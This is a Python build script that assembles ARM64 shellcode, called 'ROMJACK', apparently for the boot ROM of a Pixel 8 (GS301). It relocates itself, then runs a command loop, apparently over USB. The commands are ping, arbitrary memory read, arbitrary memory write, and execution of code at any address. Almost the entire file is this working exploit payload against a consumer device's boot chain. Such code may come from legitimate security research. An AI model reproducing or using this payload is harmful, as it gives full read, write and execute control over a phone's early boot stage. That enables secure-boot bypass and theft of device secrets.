#!/usr/bin/env python3
"""Assemble the Pixel 8 GS301 ROMJACK shellcode blob.

Output: blob of 0x400 bytes, copied from 0x020214F0 to 0x02025000 by the entry stub.
Entry stub lives at blob offset 0; main code at blob offset 0x40 (address 0x02025040).
Strings live at blob offsets 0x380 (ready) and 0x390 (pong).
"""

from pathlib import Path

from keystone import KS_ARCH_ARM64, KS_MODE_LITTLE_ENDIAN, Ks

BLOB_SIZE = 0x400
MAIN_OFF = 0x40
STR_OFF = 0x380
READY_ADDR = 0x02025000 + STR_OFF
PONG_ADDR = READY_ADDR + 0x10
BASE = 0x02025000

ENTRY_ASM = """
    movz x0, #0x14F0
    movk x0, #0x0202, lsl #16
    movz x1, #0x5000
    movk x1, #0x0202, lsl #16
    movz w2, #0x400
copy_loop:
    ldr x3, [x0], #8
    str x3, [x1], #8
    subs w2, w2, #8
    b.ne copy_loop
    movz x0, #0x1400
    movk x0, #0x0202, lsl #16
    mov sp, x0
    movz x0, #0x5040
    movk x0, #0x0202, lsl #16
    br x0
    nop
"""

MAIN_ASM = f"""
main:
    bl #0x6468
    bl #0xAE40
    bl #0xA294
    movz w0, #0x1400
    movk w0, #0x0202, lsl #16
    mov w1, wzr
    mov w2, wzr
    bl #0xB9E8

    bl zero_tmp512
    movz x10, #{READY_ADDR & 0xFFFF}
    movk x10, #{READY_ADDR >> 16}, lsl #16
    movz x9, #0x5800
    movk x9, #0x0202, lsl #16
    mov w3, #16
copy_ready:
    ldr x11, [x10], #8
    str x11, [x9], #8
    subs w3, w3, #8
    b.ne copy_ready
    bl send_tmp512

cmd_loop:
    movz x0, #0x5400
    movk x0, #0x0202, lsl #16
    mov w1, #512
    bl #0xCA9C
    bl #0xCDCC

    movz x23, #0x5400
    movk x23, #0x0202, lsl #16
    ldr w1, [x23]
    movz w2, #0x434A
    movk w2, #0x314B, lsl #16
    cmp w1, w2
    b.ne cmd_loop
    ldr w1, [x23, #4]
    cmp w1, #1
    b.eq do_ping
    cmp w1, #2
    b.eq do_read
    cmp w1, #3
    b.eq do_write
    cmp w1, #4
    b.eq do_exec
    b cmd_loop

do_ping:
    bl zero_tmp512
    movz x10, #{PONG_ADDR & 0xFFFF}
    movk x10, #{PONG_ADDR >> 16}, lsl #16
    movz x9, #0x5800
    movk x9, #0x0202, lsl #16
    mov w3, #16
copy_pong:
    ldr x11, [x10], #8
    str x11, [x9], #8
    subs w3, w3, #8
    b.ne copy_pong
    bl send_tmp512
    b cmd_loop

do_read:
    ldr x19, [x23, #8]
    ldr w20, [x23, #16]
read_loop:
    cbz w20, cmd_loop
    mov w21, w20
    cmp w21, #512
    b.ls read_size_ok
    mov w21, #512
read_size_ok:
    bl zero_tmp512
    movz x9, #0x5800
    movk x9, #0x0202, lsl #16
    mov x10, x19
    mov w3, w21
read_copy:
    cbz w3, read_copy_done
    ldrb w11, [x10], #1
    strb w11, [x9], #1
    subs w3, w3, #1
    b.ne read_copy
read_copy_done:
    bl send_tmp512
    add x19, x19, x21
    sub w20, w20, w21
    b read_loop

do_write:
    ldr x19, [x23, #8]
    ldr w20, [x23, #16]
write_loop:
    cbz w20, write_done
    movz x0, #0x5600
    movk x0, #0x0202, lsl #16
    mov w1, #512
    bl #0xCA9C
    bl #0xCDCC
    mov w21, w20
    cmp w21, #512
    b.ls write_size_ok
    mov w21, #512
write_size_ok:
    movz x10, #0x5600
    movk x10, #0x0202, lsl #16
    mov x9, x19
    mov w3, w21
write_copy:
    cbz w3, write_copy_done
    ldrb w11, [x10], #1
    strb w11, [x9], #1
    subs w3, w3, #1
    b.ne write_copy
write_copy_done:
    add x19, x19, x21
    sub w20, w20, w21
    b write_loop
write_done:
    bl zero_tmp512
    movz x10, #{PONG_ADDR & 0xFFFF}
    movk x10, #{PONG_ADDR >> 16}, lsl #16
    movz x9, #0x5800
    movk x9, #0x0202, lsl #16
    mov w3, #16
copy_pong2:
    ldr x11, [x10], #8
    str x11, [x9], #8
    subs w3, w3, #8
    b.ne copy_pong2
    bl send_tmp512
    b cmd_loop

do_exec:
    ldr x19, [x23, #8]
    ldr x0, [x23, #24]
    ldr x1, [x23, #32]
    ldr x2, [x23, #40]
    mov x8, x19
    blr x8
    mov x22, x0
    bl zero_tmp512
    movz x9, #0x5800
    movk x9, #0x0202, lsl #16
    str x22, [x9]
    bl send_tmp512
    b cmd_loop

zero_tmp512:
    movz x9, #0x5800
    movk x9, #0x0202, lsl #16
    mov w3, #512
zero_loop:
    str wzr, [x9], #4
    subs w3, w3, #4
    b.ne zero_loop
    ret

send_tmp512:
    stp x30, xzr, [sp, #-16]!
    movz x0, #0x5800
    movk x0, #0x0202, lsl #16
    mov w1, #512
    bl #0xCB30
    bl #0xCDEC
    ldp x30, xzr, [sp], #16
    ret
"""


def assemble(asm, addr):
    ks = Ks(KS_ARCH_ARM64, KS_MODE_LITTLE_ENDIAN)
    enc, count = ks.asm(asm, addr=addr)
    return bytes(enc)


def build_blob():
    entry = assemble(ENTRY_ASM, 0x020214F0)
    if len(entry) != MAIN_OFF:
        # pad or fail
        if len(entry) > MAIN_OFF:
            raise RuntimeError(f"entry stub too big: {len(entry):#x}")
        entry += b"\x00" * (MAIN_OFF - len(entry))

    main = assemble(MAIN_ASM, BASE + MAIN_OFF)
    print(f"entry={len(entry):#x} main={len(main):#x} main_end_off={MAIN_OFF + len(main):#x} str_off={STR_OFF:#x}")
    if MAIN_OFF + len(main) > STR_OFF:
        raise RuntimeError(f"main code too big: ends at {MAIN_OFF + len(main):#x} > {STR_OFF:#x}")

    blob = bytearray(entry)
    blob.extend(main)
    blob.extend(b"\x00" * (STR_OFF - len(blob)))
    blob.extend(b"ROMJACK:ready\x00\x00\x00")
    blob.extend(b"ROMJACK:pong\x00\x00\x00\x00")
    assert len(blob) <= BLOB_SIZE, hex(len(blob))
    blob.extend(b"\x00" * (BLOB_SIZE - len(blob)))
    return bytes(blob)


if __name__ == "__main__":
    blob = build_blob()
    out = Path(__file__).resolve().parent.parent / "assets" / "romjack_shellcode.bin"
    out.write_bytes(blob)
    print(f"wrote {out} ({len(blob)} bytes), ready@{READY_ADDR:#x} pong@{PONG_ADDR:#x}")
